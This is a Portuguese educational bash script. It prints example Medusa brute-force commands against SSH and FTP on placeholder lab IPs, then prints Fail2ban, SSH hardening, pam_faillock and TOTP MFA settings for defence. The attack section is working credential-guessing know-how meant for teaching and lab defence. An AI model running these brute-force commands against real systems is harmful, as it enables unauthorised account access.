#!/bin/bash
#
# comandos_medusa_e_defesa.sh
#
# FINALIDADE: EXCLUSIVAMENTE EDUCACIONAL.
# Este script demonstra (1) exemplos de uso do Medusa contra um ALVO DE
# LABORATÓRIO PRÓPRIO E ISOLADO, e (2) comandos de configuração DEFENSIVA
# (Fail2ban + hardening de SSH) para um sistema Linux.
#
# NUNCA execute a seção de ataque contra hosts que não sejam seus e que não
# estejam em uma rede de laboratório isolada (VM local, rede host-only/NAT).
# Os IPs abaixo (127.0.0.1 e 192.168.1.X) são PLACEHOLDERS — substitua pelo
# IP real da sua VM alvo de laboratório antes de executar.
#
# Uso: revise cada seção e execute manualmente os comandos relevantes.
# Este arquivo NÃO deve ser executado "as is" de ponta a ponta em produção.

set -e

echo "=============================================================="
echo " PARTE 1 - EXEMPLOS DE ATAQUE COM MEDUSA (SOMENTE LABORATÓRIO)"
echo "=============================================================="

# --- Variáveis de exemplo (ALTERE para o IP da sua VM de laboratório) ---
ALVO="192.168.1.50"        # Placeholder - IP da VM alvo do laboratório
ALVO_LOCAL="127.0.0.1"     # Placeholder - teste em loopback/localhost
USUARIO="teste"
WORDLIST="./wordlist_exemplo.txt"

echo "--- Instalação do Medusa (Kali Linux já traz por padrão) ---"
echo "sudo apt update && sudo apt install -y medusa"

echo ""
echo "--- Exemplo 1: Brute force contra SSH (usuário único) ---"
echo "medusa -h $ALVO -u $USUARIO -P $WORDLIST -M ssh -t 4 -f"
# -h   : host alvo
# -u   : usuário único testado
# -P   : arquivo de wordlist de senhas
# -M   : módulo do protocolo (ssh)
# -t 4 : 4 tentativas em paralelo
# -f   : encerra ao encontrar a primeira credencial válida

echo ""
echo "--- Exemplo 2: Brute force contra FTP (usuário único) ---"
echo "medusa -h $ALVO -u $USUARIO -P $WORDLIST -M ftp -t 4 -f"

echo ""
echo "--- Exemplo 3: Testando múltiplos usuários (arquivo usuarios.txt) ---"
echo "# Crie um arquivo usuarios.txt com um usuário de teste por linha"
echo "medusa -h $ALVO -U usuarios.txt -P $WORDLIST -M ssh -t 2"

echo ""
echo "--- Exemplo 4: Teste rápido em localhost (ambiente de laboratório) ---"
echo "medusa -h $ALVO_LOCAL -u $USUARIO -P $WORDLIST -M ssh -t 2 -f -v 4"
# -v 4 : aumenta a verbosidade da saída para fins de estudo/depuração

echo ""
echo "--- Exemplo 5: Especificando porta não padrão ---"
echo "medusa -h $ALVO -u $USUARIO -P $WORDLIST -M ssh -n 2222 -t 4 -f"

echo ""
echo "=============================================================="
echo " PARTE 2 - CONFIGURAÇÃO DEFENSIVA (EXECUTAR NA MÁQUINA ALVO)"
echo "=============================================================="

echo ""
echo "--- 2.1 Instalação e configuração básica do Fail2ban ---"
cat << 'EOF'
sudo apt update
sudo apt install -y fail2ban

# Criar arquivo de configuração local (não editar jail.conf diretamente)
sudo tee /etc/fail2ban/jail.local > /dev/null << 'JAIL'
[DEFAULT]
# Tempo que o IP permanece banido (em segundos). 3600 = 1 hora
bantime  = 3600
# Janela de tempo para contar tentativas falhas
findtime = 600
# Número máximo de tentativas falhas antes do banimento
maxretry = 5

[sshd]
enabled  = true
port     = ssh
filter   = sshd
logpath  = /var/log/auth.log
maxretry = 4
bantime  = 1800

[vsftpd]
enabled  = true
port     = ftp
filter   = vsftpd
logpath  = /var/log/vsftpd.log
maxretry = 4
JAIL

sudo systemctl enable fail2ban
sudo systemctl restart fail2ban

# Verificar status e IPs banidos
sudo fail2ban-client status
sudo fail2ban-client status sshd
EOF

echo ""
echo "--- 2.2 Hardening básico do SSH (/etc/ssh/sshd_config) ---"
cat << 'EOF'
# Faça backup antes de editar:
sudo cp /etc/ssh/sshd_config /etc/ssh/sshd_config.bak

# Edite /etc/ssh/sshd_config e ajuste/adicione:
#   PermitRootLogin no
#   PasswordAuthentication no      # usar apenas chaves públicas
#   PubkeyAuthentication yes
#   MaxAuthTries 3
#   AllowUsers usuario_autorizado
#   LoginGraceTime 20
#   Port 2222                      # opcional: reduz ruído de scanners automatizados

# Validar sintaxe antes de reiniciar o serviço
sudo sshd -t

# Reiniciar o serviço SSH
sudo systemctl restart sshd
EOF

echo ""
echo "--- 2.3 Bloqueio de conta local após tentativas falhas (pam_faillock) ---"
cat << 'EOF'
# Em /etc/pam.d/common-auth (Debian/Ubuntu) ou /etc/pam.d/system-auth (RHEL/CentOS):
# auth required pam_faillock.so preauth silent deny=5 unlock_time=900
# auth [default=die] pam_faillock.so authfail deny=5 unlock_time=900
# auth sufficient pam_faillock.so authsucc

# Verificar tentativas/bloqueios:
sudo faillock --user teste
EOF

echo ""
echo "--- 2.4 MFA para SSH com Google Authenticator (TOTP) ---"
cat << 'EOF'
sudo apt install -y libpam-google-authenticator
google-authenticator   # executar como o usuário que terá MFA

# Em /etc/pam.d/sshd adicionar:
#   auth required pam_google_authenticator.so

# Em /etc/ssh/sshd_config garantir:
#   ChallengeResponseAuthentication yes
#   AuthenticationMethods publickey,keyboard-interactive

sudo systemctl restart sshd
EOF

echo ""
echo "--- 2.5 Monitoramento rápido de tentativas de login falhas ---"
cat << 'EOF'
# Ver tentativas de autenticação recentes
sudo grep "Failed password" /var/log/auth.log | tail -n 20

# Contar tentativas falhas por IP de origem
sudo grep "Failed password" /var/log/auth.log | awk '{print $(NF-3)}' | sort | uniq -c | sort -nr
EOF

echo ""
echo "Script finalizado. Revise cada seção antes de executar comandos reais."
